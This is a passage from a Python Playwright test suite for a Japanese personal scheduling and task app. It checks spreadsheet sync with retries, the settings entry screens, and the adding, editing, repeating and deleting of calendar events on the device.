        tasks = [{"id": "a", "title": "旅行", "due": None, "priority": "high", "done": False, "createdAt": 1,
                  "subtasks": [{"id": "s1", "title": "宿", "done": True, "doneAt": int(datetime(2026, 11, 9, 9, 30).timestamp() * 1000)}]},
                 {"id": "b", "title": "古い形", "due": None, "done": False, "createdAt": 2}]
        page = self.tasks_page(tasks=tasks)
        body = page.evaluate("Sync.payload()")
        self.assertEqual([t["priority"] for t in body["tasks"]], ["高", "なし"])
        self.assertEqual(body["subtasks"], [{"parentId": "a", "parentTitle": "旅行", "id": "s1", "title": "宿", "state": "済み", "doneAt": "2026-11-09 09:30"}])

    def test_sync_retries_after_failure_and_send_now(self):
        fail = {"on": True}
        page, posts = self.sync_page(fail=fail)
        page.click(".act[data-record=wake]")
        page.clock.run_for(6000)
        page.wait_for_function("JSON.parse(localStorage.getItem('db.sync')).error", timeout=3_000)
        page.evaluate("location.hash = '#system'")
        self.assertIn("送信できませんでした", page.text_content("#sync-status"))
        fail["on"] = False
        page.click("#sync-now")
        page.wait_for_function("document.getElementById('sync-status').textContent.includes('に送信しました')", timeout=3_000)
        self.assertFalse(json.loads(page.evaluate("localStorage.getItem('db.sync')"))["dirty"])

    def test_sync_not_sent_until_configured(self):
        page, posts = self.sync_page(configured=False)
        page.click(".act[data-record=wake]")
        page.clock.run_for(6000)
        page.wait_for_timeout(300)
        self.assertEqual(posts, [])
        page.evaluate("location.hash = '#system'")
        self.assertEqual(page.text_content("#sync-status"), "未設定")
        page.click("#sync-now")
        self.assertIn("URL と合言葉", page.text_content("#sync-status"))
        page.fill("#sync-url", self.GAS)
        page.dispatch_event("#sync-url", "change")
        page.fill("#sync-token", "sync-secret")
        page.dispatch_event("#sync-token", "change")
        page.click("#sync-now")
        page.wait_for_function("document.getElementById('sync-status').textContent.includes('に送信しました')", timeout=3_000)
        self.assertEqual(len(posts), 1)

    # ---------- 設定と通知とデータ（D-051） ----------
    SET_VIEWS = ("set-kiinichi", "set-calls", "set-plan", "set-weekly")
    SET_LINKS = "els => els.map(e => [e.querySelector('.sub-link-name').textContent, e.querySelector('.sub-link-now').textContent])"

    def test_settings_entries_open_their_screens(self):
        """設定の最初の画面は5つの入口（D-266）。押すと「‹ 設定」で戻る画面が開く。カードの中身は今までどおりで、どれも1か所にだけある"""
        page = self.clock_page(10, 0, "#settings")
        self.assertEqual(page.locator("#view-settings .card").count(), 0)
        want = {"set-kiinichi": ("キィニチ", ["キィニチの話し方", "キィニチの一言", "立ち絵"]), "set-calls": ("声掛けと音", ["声掛けの通知", "効果音"]), "set-plan": ("予定の表示", ["1日の予定表", "1日の輪の色"]), "set-weekly": ("週報", ["週報"]),
                "system": ("通知とデータ", ["起動状態（確認用）", "通知の設定", "スプレッドシートへの控え", "引っ越し"])}  # 開発者向けは招待制の管理者の端末だけ（D-173）
        self.assertEqual(page.eval_on_selector_all("#view-settings .sub-link", "els => els.map(e => e.dataset.view)"), list(want))
        for view, (title, cards) in want.items():
            page.click(f"#view-settings [data-view={view}]")
            page.wait_for_selector(f"#view-{view}", state="visible")
            self.assertTrue(page.is_hidden("#view-settings"))
            head = page.eval_on_selector(f"#view-{view} .sub-header", "e => [e.querySelector('.back').textContent, e.querySelector('.label-en').textContent, e.querySelector('h1').lastChild.textContent, getComputedStyle(e).backgroundImage.includes('linear-gradient')]")
            self.assertEqual(head, ["‹ 設定", "SYSTEM" if view == "system" else "SETTINGS", title, True])
            self.assertEqual(page.eval_on_selector_all(f"#view-{view} .card h2", "els => els.filter(e => !e.closest('[hidden]')).map(e => e.textContent)"), cards)
            page.click(f"#view-{view} .back")
            page.wait_for_selector("#view-settings", state="visible")
        self.assertEqual(page.text_content("#app-version"), page.evaluate("APP_VERSION"))

    def test_settings_entries_show_the_current_state(self):
        """入口の2行目は今の設定。変えて戻ると新しい値になり、開き直しても同じ。SE でも折り返さず、5つとも最初の画面に見える（D-266）"""
        for size, safe in (((393, 852), (59, 34)), ((375, 667), (20, 0))):
            page = self.clock_page(10, 0, "#settings", size=size, safe=safe)
            links = lambda: page.eval_on_selector_all("#view-settings .sub-link", self.SET_LINKS)
            self.assertEqual(links(), [["キィニチ", "話し方：依頼人 ・ 一言：オン ・ 立ち絵：紋章"], ["声掛けと音", "声掛け：オン ・ 効果音：60"], ["予定の表示", "1日の予定表 ・ 1日の輪の色"], ["週報", "週報の作成：オン"], ["通知とデータ", "通知の登録 ・ 控え ・ 引っ越し"]])
            at = page.eval_on_selector_all("#view-settings .sub-link", "els => els.map(e => { const g = document.createRange(); g.selectNodeContents(e.querySelector('.sub-link-now')); return [g.getClientRects().length, Math.round(e.getBoundingClientRect().height), e.getBoundingClientRect().bottom < document.querySelector('.tabbar').getBoundingClientRect().top]; })")
            self.assertEqual(at, [[1, 68, True]] * 5, size)
        page.click("#view-settings [data-view=set-kiinichi]")
        page.click("#view-set-kiinichi [data-tone=sweet]")
        page.click("#pref-lines")
        page.evaluate("localStorage.setItem('db.portrait', JSON.stringify({ w: 300, h: 600, alpha: false, scale: 1, x: 0, y: 0 }))")
        page.click("#view-set-kiinichi .back")
        page.click("#view-settings [data-view=set-calls]")
        page.click("#pref-voice")
        page.evaluate("() => { const e = document.getElementById('sound-volume'); e.value = '0'; e.dispatchEvent(new Event('input')); }")
        page.click("#view-set-calls .back")
        page.click("#view-settings [data-view=set-weekly]")
        page.click("#pref-weekly")
        page.click("#view-set-weekly .back")
        page.wait_for_selector("#view-settings", state="visible")
        now = ["話し方：身内 ・ 一言：オフ ・ 立ち絵：写真", "声掛け：オフ ・ 効果音：オフ", "1日の予定表 ・ 1日の輪の色", "週報の作成：オフ", "通知の登録 ・ 控え ・ 引っ越し"]
        self.assertEqual([x[1] for x in links()], now)
        page.evaluate("localStorage.removeItem('db.portrait')")
        page.reload()
        page.wait_for_function("dialogue !== null")
        self.assertEqual([x[1] for x in links()], [now[0].replace("写真", "紋章")] + now[1:])

    # ---------- 予定（アプリの中が正本。D-164〜D-167） ----------
    def ms(self, day, h=0, m=0, month=11):
        return int(datetime(2026, month, day, h, m).timestamp() * 1000)

    def stored_events(self, page):
        return json.loads(page.evaluate("localStorage.getItem('db.events') || '[]'"))

    def test_events_without_google(self):
        """Google カレンダーにはつながない（D-164）。設定がなくても予定を足せ、この端末に残る。「仮」の印・仮の予定・カレンダーの欄はない"""
        reads = []
        page, posts = self.sync_page(configured=False, reads=reads)
        self.assertEqual(page.query_selector_all(".sample-tag"), [])
        for sel in ("#calendar-status", "#calendar-now", "#calendar-note", ".sample-note", "#summary-no-calendar"):
            self.assertEqual(page.query_selector(sel), None, sel)
        self.assertFalse(page.evaluate("'ready' in Calendar || 'change' in Calendar"))
        page.evaluate("location.hash = '#schedule'")
        self.assertTrue(page.is_visible("#event-add-open"))
        self.show_day(page, "2026-11-12")
        self.assertEqual(page.eval_on_selector_all("#schedule-days .schedule-day[data-date='2026-11-12'] .schedule-row:not(.routine-summary):not(.routine-row-item)", "els => els.length"), 0)  # 仮の予定は出さない（11/12 には 18:00 の仮の予定があった）
        page.click("#day-today")
        page.click("#event-add-open")
        page.fill("#event-title", "歯医者")
        page.fill("#event-start", "17:30")
        page.fill("#event-end", "18:00")
        page.fill("#event-memo", "保険証を持つ")
        page.click("#event-save")
        page.wait_for_selector("#event-form", state="hidden", timeout=3_000)
        page.wait_for_timeout(300)
        self.assertEqual(reads, [])  # どこにも読みに行かない
        self.assertEqual(posts, [])
        ev = self.stored_events(page)
        self.assertEqual([{k: e[k] for k in ("title", "memo", "allDay", "date", "endDate", "start", "end", "seriesId")} for e in ev],
                         [{"title": "歯医者", "memo": "保険証を持つ", "allDay": False, "date": "2026-11-09", "endDate": None, "start": "17:30", "end": "18:00", "seriesId": None}])
        self.assertIn(["17:30", "歯医者保険証を持つ"], [r[:2] for r in self.schedule_rows(page, "2026-11-09")])
        self.assertEqual(page.text_content("#schedule-days .schedule-day[data-date='2026-11-09'] .event-sub"), "保険証を持つ")  # メモは名前の下に小さく
        page.evaluate("location.hash = '#home'")
        page.clock.run_for(1000)
        page.reload()
        page.wait_for_function("dialogue !== null", timeout=3_000)
        self.assertEqual(len(self.stored_events(page)), 1)  # 開き直しても残る

    def test_schema5_removes_google_calendar_copy(self):
        """古い形（schema 4）のデータを開くと、Google の予定の控え（db.calendar・db.calendarError）を消す。予定は取り込まない（D-164）"""
        init = ("localStorage.setItem('db.meta', JSON.stringify({ schema: 4 }));"
                "localStorage.setItem('db.calendar', JSON.stringify({ fetchedAt: 1, events: [{ title: '旅行', start: 0, end: 1, allDay: false }] }));"
                "localStorage.setItem('db.calendarError', JSON.stringify({ at: 1, message: 'x' }));")
        page = self.clock_page(10, 0, init_script="if (!sessionStorage.getItem('once')) { sessionStorage.setItem('once', '1');" + init + "}")
        self.assertEqual(page.evaluate("[localStorage.getItem('db.calendar'), localStorage.getItem('db.calendarError')]"), [None, None])
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.meta')"))["schema"], 7)
        self.assertEqual(self.stored_events(page), [])

    def test_event_add_edit_delete_and_undo(self):
        """足す・直す（終日にする）・消す。消すときは確かめ、消したあと5秒は取り消せる（D-165 ⑥）"""
        page = self.schedule_page(hour=10)
        page.click("#event-add-open")
        self.assertEqual(page.evaluate(self.GOLD_FILLS.replace("#view-timer *, #timer-sheet *, #pomo-sheet *", "#view-schedule *, #event-sheet *")), ["event-save"])  # 金の塗りは「保存」だけ（下から出る画面を含む）
        self.assertEqual([page.input_value("#event-date"), page.input_value("#event-start"), page.input_value("#event-end")], ["2026-11-09", "11:00", "12:00"])
        page.click("#event-save")
        self.assertIn("名前", page.text_content("#event-form-status"))
        page.fill("#event-title", "歯医者")
        page.fill("#event-start", "17:30")
        page.fill("#event-end", "17:30")
        page.click("#event-save")
        self.assertIn("違う時刻", page.text_content("#event-form-status"))
        page.fill("#event-end", "18:00")
        page.click("#event-save")
        page.wait_for_selector("#event-form", state="hidden", timeout=3_000)
        self.assertIn("「歯医者」を追加しました", page.text_content("#event-status"))
        self.assertIn(["17:30", "歯医者"], [r[:2] for r in self.schedule_rows(page, "2026-11-09")])
        first = self.stored_events(page)[0]
        # 直す：終日にする（id はそのまま）
        page.click("#schedule-days .schedule-day[data-date='2026-11-09'] .event-row")
        self.assertEqual(page.text_content("#event-form-title"), "予定を編集")
        self.assertEqual(page.input_value("#event-title"), "歯医者")
        page.click("#event-allday")
        self.assertTrue(page.is_hidden("#event-times"))
        page.fill("#event-date", "2026-11-10")
        page.click("#event-save")
        page.wait_for_selector("#event-form", state="hidden", timeout=3_000)
        ev = self.stored_events(page)
        self.assertEqual([(e["id"], e["allDay"], e["date"], e["endDate"], e["start"]) for e in ev], [(first["id"], True, "2026-11-10", "2026-11-10", None)])
        self.assertEqual([r[:2] for r in self.schedule_rows(page, "2026-11-10")][0], ["終日", "歯医者"])
        # 消す：確認してから。取り消すと戻る
        self.show_day(page, "2026-11-10")
        page.click("#schedule-days .schedule-day[data-date='2026-11-10'] .event-row")
        page.click("#event-delete")
        self.assertIn("削除しますか", page.text_content("#confirm-text"))
        page.click("#confirm-cancel")
        self.assertEqual(len(self.stored_events(page)), 1)
        page.click("#event-delete")
        page.click("#confirm-ok")
        page.wait_for_selector("#event-form", state="hidden", timeout=3_000)
        page.wait_for_selector("#schedule-toast:not([hidden])", timeout=3_000)
        self.assertIn("「歯医者」を削除しました", page.text_content("#schedule-toast"))
        self.assertEqual(self.stored_events(page), [])
        self.assertNotIn("歯医者", page.text_content("#schedule-days"))
        page.click("#schedule-toast .undo")
        self.assertEqual([e["id"] for e in self.stored_events(page)], [first["id"]])
        self.assertIn("歯医者", page.text_content("#schedule-days"))
        # もう一度消して、5秒たつと取り消せない
        page.click("#schedule-days .schedule-day[data-date='2026-11-10'] .event-row")
        page.click("#event-delete")
        page.click("#confirm-ok")
        page.wait_for_selector("#schedule-toast:not([hidden])", timeout=3_000)
        page.clock.run_for(5100)
        self.assertTrue(page.is_hidden("#schedule-toast"))
        self.assertEqual(self.stored_events(page), [])

    def test_event_allday_can_span_days(self):
        """終日の予定は、始まりの日から終わりの日まで（含む）で足せる・直せる。31日まで（D-077・D-165）"""
        page = self.schedule_page(hour=10)
        page.click("#event-add-open")
        self.assertTrue(page.is_hidden("#event-days"))  # 終日でないときは出さない
        page.fill("#event-title", "帰省")
        page.click("#event-allday")
        self.assertTrue(page.is_visible("#event-days"))
        self.assertTrue(page.is_hidden("#event-times"))
        self.assertEqual(page.text_content("#event-date-label"), "始まりの日")
        self.assertEqual(page.input_value("#event-end-date"), "2026-11-09")  # 初めは同じ日
        page.fill("#event-date", "2026-11-11")
        self.assertEqual(page.input_value("#event-end-date"), "2026-11-11")  # 始まりを動かすと終わりもついてくる
        page.fill("#event-end-date", "2026-11-13")
        page.click("#event-save")
        page.wait_for_selector("#event-form", state="hidden", timeout=3_000)
        self.assertEqual([(e["date"], e["endDate"], e["allDay"]) for e in self.stored_events(page)], [("2026-11-11", "2026-11-13", True)])
        for d in ("2026-11-11", "2026-11-12", "2026-11-13"):
            self.assertIn(["終日", "帰省"], [r[:2] for r in self.schedule_rows(page, d)])
        self.assertNotIn(["終日", "帰省"], [r[:2] for r in self.schedule_rows(page, "2026-11-14")])
        # 直す：終わりの日が戻り、始まりを1日後ろにすると期間ごと動く
        self.show_day(page, "2026-11-12")
        page.click("#schedule-days .schedule-day[data-date='2026-11-12'] .event-row")
        self.assertEqual([page.input_value("#event-date"), page.input_value("#event-end-date")], ["2026-11-11", "2026-11-13"])
        page.fill("#event-date", "2026-11-12")
        self.assertEqual(page.input_value("#event-end-date"), "2026-11-14")
        page.click("#event-save")
        page.wait_for_selector("#event-form", state="hidden", timeout=3_000)
        self.assertEqual([(e["date"], e["endDate"]) for e in self.stored_events(page)], [("2026-11-12", "2026-11-14")])
        # 期間がおかしいときは保存しない
        page.click("#event-add-open")
        page.fill("#event-title", "合宿")
        page.click("#event-allday")
        self.assertEqual(page.input_value("#event-date"), "2026-11-12")  # 足すときの日は「1日」で見ている日（D-169）
        page.fill("#event-date", "2026-11-09")
        page.fill("#event-end-date", "2026-11-08")
        page.click("#event-save")
        self.assertIn("始まりの日以降", page.text_content("#event-form-status"))
        page.fill("#event-end-date", "2026-12-10")  # 32日
        page.click("#event-save")
        self.assertIn("31日まで", page.text_content("#event-form-status"))
        self.assertEqual(len(self.stored_events(page)), 1)
        page.fill("#event-end-date", "2026-12-09")  # ちょうど31日
        page.click("#event-save")
        page.wait_for_selector("#event-form", state="hidden", timeout=3_000)
        self.assertEqual([(e["date"], e["endDate"]) for e in self.stored_events(page) if e["title"] == "合宿"], [("2026-11-09", "2026-12-09")])

    def test_event_weekly_repeat_this_one_or_after(self):
        """毎週くり返す（D-166）：曜日で選ぶ。再来月の終わりまで作る。直す・消すは「この回だけ／これ以降すべて」。曜日を変えるのは、これ以降すべてだけ"""
        page = self.schedule_page(hour=10)  # 2026-11-09（月）
        page.click("#event-add-open")
        page.fill("#event-title", "英会話")
        page.fill("#event-start", "19:00")
        page.fill("#event-end", "20:00")
        page.click("#event-repeat [data-day='1']")
        page.click("#event-repeat [data-day='3']")
        self.assertEqual(page.eval_on_selector_all("#event-repeat [data-day]", "els => els.filter((e) => e.getAttribute('aria-pressed') === 'true').map((e) => e.dataset.day)"), ["1", "3"])
        page.click("#event-allday")
        self.assertTrue(page.is_hidden("#event-days"))  # くり返す終日の予定は1日だけ（D-166 ⑤）
        page.click("#event-allday")
        page.click("#event-save")
        page.wait_for_selector("#event-form", state="hidden", timeout=3_000)
        self.assertIn("（毎週 月・水）", page.text_content("#event-status"))
        ev = self.stored_events(page)
        dates = sorted(e["date"] for e in ev)
        self.assertEqual(dates[0], "2026-11-09")
        self.assertEqual(dates[-1], "2027-01-27")  # 再来月（1月）の終わりまで
        self.assertTrue(all(datetime.strptime(d, "%Y-%m-%d").weekday() in (0, 2) for d in dates))
        self.assertEqual(len(dates), 24)
        self.assertEqual(len({e["seriesId"] for e in ev}), 1)
        series = json.loads(page.evaluate("localStorage.getItem('db.eventSeries')"))
        self.assertEqual([(x["days"], x["from"], x["through"]) for x in series], [([1, 3], "2026-11-09", "2027-01-31")])
        self.assertIn("毎週 月・水", page.text_content("#schedule-days .schedule-day[data-date='2026-11-09'] .event-sub"))
        # この回だけ直す
        self.show_day(page, "2026-11-11")
        page.click("#schedule-days .schedule-day[data-date='2026-11-11'] .event-row")
        page.fill("#event-title", "英会話（休講）")
        page.click("#event-save")
        page.wait_for_selector("#event-scope[open]", timeout=3_000)
        self.assertTrue(page.is_visible("#event-scope-one"))
        self.assertEqual(page.text_content("#event-scope-title"), "くり返しの予定を編集")
        self.assertEqual(page.text_content("#event-scope-text"), "「英会話」（毎週 月・水）")
        self.assertEqual(page.text_content("#event-scope-one"), "この回だけ11/11(水) の英会話だけを編集します")  # 何が変わるかを添える（D-168）
        self.assertEqual(page.text_content("#event-scope-after-sub"), "11/11(水) から先の、毎週 月・水の英会話を編集します")
        page.click("#event-scope-cancel")  # やめると何も変えない
        self.assertTrue(page.is_visible("#event-form"))
        self.assertEqual(len([e for e in self.stored_events(page) if e["title"] == "英会話"]), 24)
        page.click("#event-save")
        page.click("#event-scope-one")
        page.wait_for_selector("#event-form", state="hidden", timeout=3_000)
        self.assertEqual(sorted(e["date"] for e in self.stored_events(page) if e["title"] != "英会話"), ["2026-11-11"])
        # 曜日を変える：これ以降すべてだけ。前の回はくり返しから外れて残る
        self.show_day(page, "2026-11-16")
        page.click("#schedule-days .schedule-day[data-date='2026-11-16'] .event-row")
        page.click("#event-repeat [data-day='3']")  # 水を外す
        page.click("#event-save")
        page.wait_for_selector("#event-scope[open]", timeout=3_000)
        self.assertTrue(page.is_hidden("#event-scope-one"))
        self.assertEqual(page.text_content("#event-scope-after-sub"), "11/16(月) から先を、毎週 月にします")
        self.assertTrue(page.is_visible("#event-scope-note"))
        page.click("#event-scope-after")
        page.wait_for_selector("#event-form", state="hidden", timeout=3_000)
        ev = self.stored_events(page)
        self.assertEqual(sorted((e["date"], e["seriesId"] is None) for e in ev if e["date"] < "2026-11-16"), [("2026-11-09", True), ("2026-11-11", True)])
        later = sorted(e["date"] for e in ev if e["date"] >= "2026-11-16")
        self.assertTrue(all(datetime.strptime(d, "%Y-%m-%d").weekday() == 0 for d in later))
        self.assertEqual((later[0], later[-1]), ("2026-11-16", "2027-01-25"))
        self.assertEqual(len(json.loads(page.evaluate("localStorage.getItem('db.eventSeries')"))), 1)
        # これ以降すべて消す → 取り消すと戻る
        before = page.evaluate("localStorage.getItem('db.events')")
        self.show_day(page, "2026-11-23")
        page.click("#schedule-days .schedule-day[data-date='2026-11-23'] .event-row")
        page.click("#event-delete")
        page.wait_for_selector("#event-scope[open]", timeout=3_000)
        self.assertEqual(page.text_content("#event-scope-title"), "くり返しの予定を削除")
        self.assertEqual(page.text_content("#event-scope-after-sub"), "11/23(月) から先の、毎週 月の英会話を削除します")
        page.click("#event-scope-after")
        page.wait_for_selector("#schedule-toast:not([hidden])", timeout=3_000)
        self.assertIn("この回から削除しました", page.text_content("#schedule-toast"))
        self.assertEqual(sorted(e["date"] for e in self.stored_events(page)), ["2026-11-09", "2026-11-11", "2026-11-16"])
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.eventSeries')")), [])
        page.click("#schedule-toast .undo")
        self.assertEqual(page.evaluate("localStorage.getItem('db.events')"), before)
        # 輪の上で動かす（保存）は「この回だけ」（D-166 ④）
        page.evaluate("""() => { const e = Calendar.eventsOn(parseDay('2026-11-30'))[0].ref;
          Calendar.update(e.id, { title: e.title, memo: e.memo, allDay: false, date: '2026-11-30', start: '18:00', end: '19:00', repeat: e.repeat }, 'one'); }""")
        mondays = {e["date"]: e["start"] for e in self.stored_events(page) if e["date"] in ("2026-11-23", "2026-11-30", "2026-12-07")}
        self.assertEqual(mondays, {"2026-11-23": "19:00", "2026-11-30": "18:00", "2026-12-07": "19:00"})

    def test_events_tidy_old_and_extend_repeat(self):
        """開いたとき：終わりの日から90日たった予定を消す（D-165 ⑤）。くり返しは再来月の終わりまで作り足す（日が変わったときも）。一度作った日より前は作り直さない"""
        events = [{"id": "old", "title": "古い", "allDay": False, "date": "2026-08-10", "start": "10:00", "end": "11:00"},
                  {"id": "keep", "title": "残す", "allDay": False, "date": "2026-08-11", "start": "10:00", "end": "11:00"},
                  {"id": "long", "title": "長い旅", "allDay": True, "date": "2026-08-01", "endDate": "2026-08-12"},
                  {"id": "r1", "title": "ジム", "allDay": False, "date": "2026-11-16", "start": "07:00", "end": "08:00", "seriesId": "s1"}]
        series = [{"id": "s1", "title": "ジム", "memo": "", "allDay": False, "start": "07:00", "end": "08:00", "days": [1], "from": "2026-11-02", "through": "2026-11-30"}]
        init = ("if (!sessionStorage.getItem('once')) { sessionStorage.setItem('once', '1'); localStorage.setItem('db.events', %s); localStorage.setItem('db.eventSeries', %s); }"
                % (json.dumps(json.dumps(events)), json.dumps(json.dumps(series))))
        page = self.clock_page(10, 0, init_script=init)  # 2026-11-09。90日前は 08-11
        ev = self.stored_events(page)
        self.assertEqual(sorted(e["id"] for e in ev if e["seriesId"] is None), ["keep", "long"])
        gym = sorted(e["date"] for e in ev if e["seriesId"] == "s1")
        self.assertEqual(gym[0], "2026-11-16")  # 11/23 は消した回（作ってあった分）なので作り直さない
        self.assertNotIn("2026-11-23", gym)
        self.assertEqual(gym[1:3], ["2026-12-07", "2026-12-14"])
        self.assertEqual(gym[-1], "2027-01-25")
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.eventSeries')"))[0]["through"], "2027-01-31")
        # 日が変わった（12月になった）：2月の分を作り足す
        page.clock.set_system_time(datetime(2026, 12, 1, 10, 0))
        page.clock.run_for(61_000)
        page.wait_for_function("JSON.parse(localStorage.getItem('db.eventSeries'))[0].through === '2027-02-28'", timeout=3_000)
        self.assertEqual(sorted(e["date"] for e in self.stored_events(page) if e["seriesId"] == "s1")[-1], "2027-02-22")

    def test_date_time_fields_stay_inside_on_iphone(self):
        """iPhone は、幅を % で決めた日付・時刻の欄だけ、左右の余白と縁の分を幅に上乗せする（D-202）。
        同じ動き（content-box）を真似しても、どの画面の日付・時刻の欄も、入っている面の内側に収まり、となりと重ならない"""
        page = self.schedule_page(size=(375, 667))
        page.evaluate("""document.styleSheets[0].insertRule("input:is([type='date'], [type='time']) { box-sizing: content-box !important; }", document.styleSheets[0].cssRules.length)""")
        sheets = page.evaluate("""() => [...document.querySelectorAll('dialog')].filter((d) => d.querySelector('input:is([type=date], [type=time])')).map((d) => {
          for (const e of d.querySelectorAll('[hidden]')) e.hidden = false; // 終日・期間などで隠れている欄も測る
          d.showModal();
          const box = d.getBoundingClientRect(), pad = parseFloat(getComputedStyle(d).paddingRight);
          const over = [...d.querySelectorAll('input:is([type=date], [type=time])')].map((i) => [i.id, i.getBoundingClientRect()])
            .filter(([, r]) => r.width && (r.left < box.left + pad - 0.5 || r.right > box.right - pad + 0.5)).map(([id, r]) => [id, r.left, r.right]);
          const out = [d.id, over, d.scrollWidth - d.clientWidth];
          d.close();
          return out;
        })""")
        self.assertGreaterEqual({s[0] for s in sheets}, {"event-sheet", "slot", "routine-band", "routine-day"})
        self.assertEqual([s for s in sheets if s[1] or s[2] > 0], [])
        for row in ("#event-times",):  # 初期設定の時刻の欄は test_setup_pages_fit_and_lines_stay_in_two_rows で測る
            boxes = page.evaluate("""(sel) => { const row = document.querySelector(sel); const d = row.closest('dialog');
              if (d) d.showModal();
              row.hidden = false;
              const out = [...row.querySelectorAll('input')].map((i) => { const r = i.getBoundingClientRect(); return [r.left, r.right, r.height]; });
              if (d) d.close(); return out; }""", row)
            self.assertEqual(len(boxes), 2, row)
            self.assertGreater(boxes[0][1] - boxes[0][0], 80, row)
            self.assertLess(boxes[0][1], boxes[1][0], row)  # 始まりと終わりが重ならない
            self.assertLessEqual(boxes[1][1], 375 - 16 + 0.5, row)
            self.assertGreaterEqual(min(b[2] for b in boxes), 44, row)  # 押す所の高さは変えない

    def test_event_sheet_layout(self):
        """予定を足す・直すは下から出る画面（D-168）。輪と一覧は動かない。日付は1つの欄（「2026/11/09(月)」。今日なら「今日」）。
        足すときの日付は、1日の表示なら見ている日、月の表示ならマス目で選んでいる日（D-169）。
        始まり → 終わりを1行に、初めは1時間で、始まりを変えると終わりも同じ長さで動く。SE でも「保存」が見える。一覧は行を押して直す"""
        page = self.schedule_page(hour=10, size=(375, 667))
        # 月の表示：選んでいる日（11/20）。足さずに閉じる
        page.click("#schedule-mode-month")
        page.click("#cal-grid .cal-cell[data-date='2026-11-20']")
        page.click("#event-add-open")
        self.assertEqual(page.input_value("#event-date"), "2026-11-20")
        self.assertEqual(page.text_content("#event-date-text"), "2026/11/20(金)")
        self.assertTrue(page.is_hidden("#event-date-today"))
        page.click("#event-cancel")
        page.wait_for_selector("#event-sheet", state="hidden", timeout=3_000)
        # 1日の表示：見ている日（11/10）
        page.click("#schedule-mode-day")
        page.click("#day-today")
        page.click("#day-next")
        page.click("#event-add-open")
        self.assertEqual(page.input_value("#event-date"), "2026-11-10")
        page.click("#event-cancel")
        page.wait_for_selector("#event-sheet", state="hidden", timeout=3_000)
        page.click("#day-today")
        y = page.eval_on_selector(".schedule-bar", "e => e.getBoundingClientRect().top")
        page.click("#event-add-open")
        self.assertTrue(page.evaluate("document.getElementById('event-sheet').open"))
        self.assertEqual(page.eval_on_selector(".schedule-bar", "e => e.getBoundingClientRect().top"), y)  # ページは押し下げない
        self.assertEqual(page.input_value("#event-date"), "2026-11-09")
        self.assertEqual(page.text_content("#event-repeat-hint"), "曜日を選ぶと毎週入ります")
        self.assertEqual(page.text_content("#event-date-text"), "2026/11/09(月)")
        self.assertTrue(page.is_visible("#event-date-today"))
        self.assertEqual([page.input_value("#event-start"), page.input_value("#event-end")], ["11:00", "12:00"])
        self.assertEqual(page.text_content("#event-dur"), "1時間（始まりをずらすと終わりもずれます）")
        page.fill("#event-start", "19:00")
        self.assertEqual(page.input_value("#event-end"), "20:00")  # 同じ長さで動く
        page.fill("#event-end", "20:30")
        self.assertIn("1時間30分", page.text_content("#event-dur"))
        page.fill("#event-start", "23:00")
        self.assertEqual(page.input_value("#event-end"), "00:30")  # 自分で直した長さを保つ。次の日にまたぐ
        self.assertIn("次の日の 00:30 まで", page.text_content("#event-dur"))
        page.fill("#event-date", "2026-11-12")
        self.assertEqual(page.text_content("#event-date-text"), "2026/11/12(木)")
        self.assertTrue(page.is_hidden("#event-date-today"))
        page.click("#event-repeat [data-day='4']")
        self.assertEqual(page.text_content("#event-repeat-now"), "毎週 木")
        # SE：中だけスクロールし、「やめる」「保存」はいつも画面の中
        inside = """() => { const v = innerHeight; return ['event-cancel', 'event-save'].every((id) => {
          const r = document.getElementById(id).getBoundingClientRect(); return r.top >= 0 && r.bottom <= v; }); }"""
        self.assertTrue(page.evaluate(inside))
        page.evaluate("document.getElementById('event-sheet').scrollTop = 0")
        self.assertTrue(page.evaluate(inside))
        page.click("#event-repeat [data-day='4']")
        page.fill("#event-title", "夜の電話")
        page.fill("#event-start", "18:00")
        page.click("#event-save")
        page.wait_for_selector("#event-sheet", state="hidden", timeout=3_000)
        self.assertEqual([(e["date"], e["start"], e["end"]) for e in self.stored_events(page)], [("2026-11-12", "18:00", "19:30")])
        # 一覧：鉛筆はなく、行全体を押すと直す画面。始まりの下に終わりの時刻、右に「›」
        self.show_day(page, "2026-11-12")
        row = "#schedule-days .schedule-day[data-date='2026-11-12'] .event-row"
        self.assertEqual(page.query_selector_all("#view-schedule .event-edit"), [])
        self.assertEqual([page.text_content(row + " .schedule-time"), page.text_content(row + " .schedule-end"), page.text_content(row + " .row-go")], ["18:00", "〜19:30", "›"])
        self.assertEqual(page.get_attribute(row, "role"), "button")
        page.click(row + " .schedule-title")
        self.assertEqual(page.text_content("#event-form-title"), "予定を編集")
        self.assertEqual(page.input_value("#event-title"), "夜の電話")
        page.click("#event-cancel")
        page.wait_for_selector("#event-sheet", state="hidden", timeout=3_000)
        page.focus(row)
        page.keyboard.press("Enter")  # キーボードでも開く
        self.assertTrue(page.is_visible("#event-sheet"))

    def test_long_memo_opens_in_place(self):
        """長いメモ（D-205）：2行に入りきらない行だけ、押すと編集の画面ではなく、その場で全文が開く。直すのは開いた中の「編集 ›」から（D-209）。
        入りきるメモの行は今までどおり押すと直す画面。月と1日の両方で同じ"""
        long = "渋谷で手芸屋\n・アーマーの素材選定\n・布の見本をもらう\n・帰りに駅で昼を食べる"
        events = [{**_ev(1, "2026-11-09", "さきおねー"), "memo": long}, {**_ev(2, "2026-11-09", "歯医者", "18:00", "18:30"), "memo": "保険証"},
                  {**_ev(3, "2026-11-09", "打ち合わせ", "12:00", "13:00"), "memo": long}]
        for size in ((393, 852), (375, 667)):
            for mode, box in (("month", "#cal-day-list"), ("day", "#schedule-days")):
                page = self.schedule_page(mode=mode, events=events, size=size)
                rows = page.locator(box + " .event-row")
                state = lambda i: rows.nth(i).evaluate("""(e) => { const f = e.querySelector('.memo-full'), t = e.querySelector('.memo-toggle');
                  return [e.classList.contains('memo-row'), f ? !f.hidden : null, t ? t.textContent : e.querySelector('.row-go').textContent, t ? t.getAttribute('aria-expanded') : null]; }""")
                self.assertEqual([state(i) for i in range(3)], [[True, False, "開く ▾", "false"], [True, False, "開く ▾", "false"], [False, None, "›", None]])
                rows.nth(0).locator(".schedule-title").click()  # 行のどこを押しても開く
                self.assertEqual(state(0), [True, True, "閉じる ▴", "true"])
                self.assertFalse(page.is_visible("#event-sheet"))
                self.assertEqual(rows.nth(0).locator(".memo-full p").inner_text(), long)
                self.assertFalse(rows.nth(0).locator(".event-memo").is_visible())  # 同じ文を2回出さない
